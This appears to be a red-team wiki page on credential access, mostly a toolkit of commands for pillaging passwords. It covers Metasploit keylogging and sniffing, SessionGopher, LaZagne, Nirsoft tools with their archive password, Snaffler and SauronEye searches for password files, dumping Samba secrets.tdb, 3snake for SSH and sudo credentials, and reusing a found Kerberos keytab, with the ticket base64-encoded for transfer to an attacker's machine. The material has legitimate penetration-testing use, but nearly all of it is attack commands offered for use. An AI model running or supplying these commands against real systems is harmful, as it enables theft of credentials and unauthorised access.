# Credential Access

- [Methodology](#CredentialAccess-Methodology)
- [Pillaging toolset](#CredentialAccess-Pillagingtoolset)
  - [Windows](#CredentialAccess-Windows)
    - [Pillaging with Metasploit](#CredentialAccess-PillagingwithMetasploit)
    - [SessionGopher](#CredentialAccess-SessionGopher)
    - [Lazagne](#CredentialAccess-Lazagne)
    - [Nirsoft Password Recovery Tools](#CredentialAccess-NirsoftPasswordRecoveryTools)
    - [Snaffler](#CredentialAccess-Snaffler)
    - [SauronEye (very fast)](#CredentialAccess-SauronEye(veryfast))
  - [Linux](#CredentialAccess-Linux)
    - [Dump Samba secrets](#CredentialAccess-DumpSambasecrets)
    - [Dump SSH and sudo creds](#CredentialAccess-DumpSSHandsudocreds)
    - [Keytab file](#CredentialAccess-Keytabfile)

Credential Access consists of techniques for stealing credentials like account names and passwords. Techniques used to get credentials include keylogging or credential dumping. Using legitimate credentials can give adversaries access to systems, make them harder to detect, and provide the opportunity to create more accounts to help achieve their goals.

# Methodology

- [Unsecured Credentials](/display/STA/Unsecured+Credentials)
- [Adversary-in-the-Middle](/display/DOPE/Adversary-in-the-Middle)
- Credentials from Password Stores
- Input Capture
- OS Credential Dumping

# Pillaging toolset

## Windows

#### Pillaging with Metasploit

```
run post/windows/gather/
run post/windows/gather/enum_applications
run post/windows/gather/credentials
run post/windows/capture/
screenshot

keyscan_start
keyscan_dump

use sniffer
sniffer_interfaces
sniffer_start 2
sniffer_dump 2 /tmp/mpe.pcap
sniffer_stop 2
```

#### SessionGopher

Quietly digging up saved session information for PuTTY, WinSCP, FileZilla, SuperPuTTY, and RDP

<https://github.com/Arvanaghi/SessionGopher>  
Invoke-SessionGopher -Thorough

#### Lazagne

<https://github.com/AlessandroZ/LaZagne>

#### Nirsoft Password Recovery Tools

<https://www.nirsoft.net/password_recovery_tools.html>

Command line is supported:   
<https://www.nirsoft.net/protected_downloads/passreccommandline.zip>

If you want to download a package of all Windows password recovery tools in one zip file: <https://www.nirsoft.net/packages/passrecenc.zip>.

The password to extract the files is nirsoft123

#### Snaffler

<https://github.com/SnaffCon/Snaffler>

It gets a list of Windows computers from Active Directory, then spreads out its snaffly appendages to them all to figure out which ones have file shares, and whether you can read them.

`snaffler.exe -s -o snaffler.log`

#### SauronEye (very fast)

<https://github.com/vivami/SauronEye>

SauronEye is a search tool built to aid red teams in finding files containing specific keywords.

```
SauronEye.exe -d C:\Users\vincent\Desktop\ --filetypes .txt .doc .docx .xls --contents --keywords password pass* -v
SauronEye.exe --directories C:\ \\SOMENETWORKDRIVE\C$ --filetypes .txt .bat .docx .conf --contents --keywords password pass*
SauronEye.exe -d "C:\Users\user\Path with a space" -d "\\SOME NETWORK DRIVE\C$" --filetypes .txt --keywords password pass*
```

## Linux

#### Dump Samba secrets

If you find a .tdb file:

`tdbdump /var/lib/samba/private/secrets.tdb`

#### Dump SSH and sudo creds

<https://github.com/blendin/3snake>

#### Keytab file

A keytab is a file containing pairs of Kerberos principals and encrypted keys (which are derived from the Kerberos password). You can use a keytab file to authenticate to various remote systems using Kerberos without entering a password. However, when you change your Kerberos password, you will need to recreate all your keytabs. The purpose of the Keytab file is to allow the user to access distinct Kerberos Services without being prompted for a password at each Service. Furthermore, it allows scripts and daemons to login to Kerberos Services without the need to store clear-text passwords or for human intervention.

```
# Get TGT
kinit -k -t mynewfound.keytab username

# Confirm TGT is there
klist
# We can now ask for privileged resources with smbclient etc.

# Extract ticket
# Use kvno print key version numbers of Kerberos principals
kvno cifs\DC
base64 /tmp/krb5cc_123
# Transfer ticket to attacker's machine
base64 -d krb.txt > /tmp/krb5cc_123
export KRB5CCNAME = /tmp/krb5cc_123
```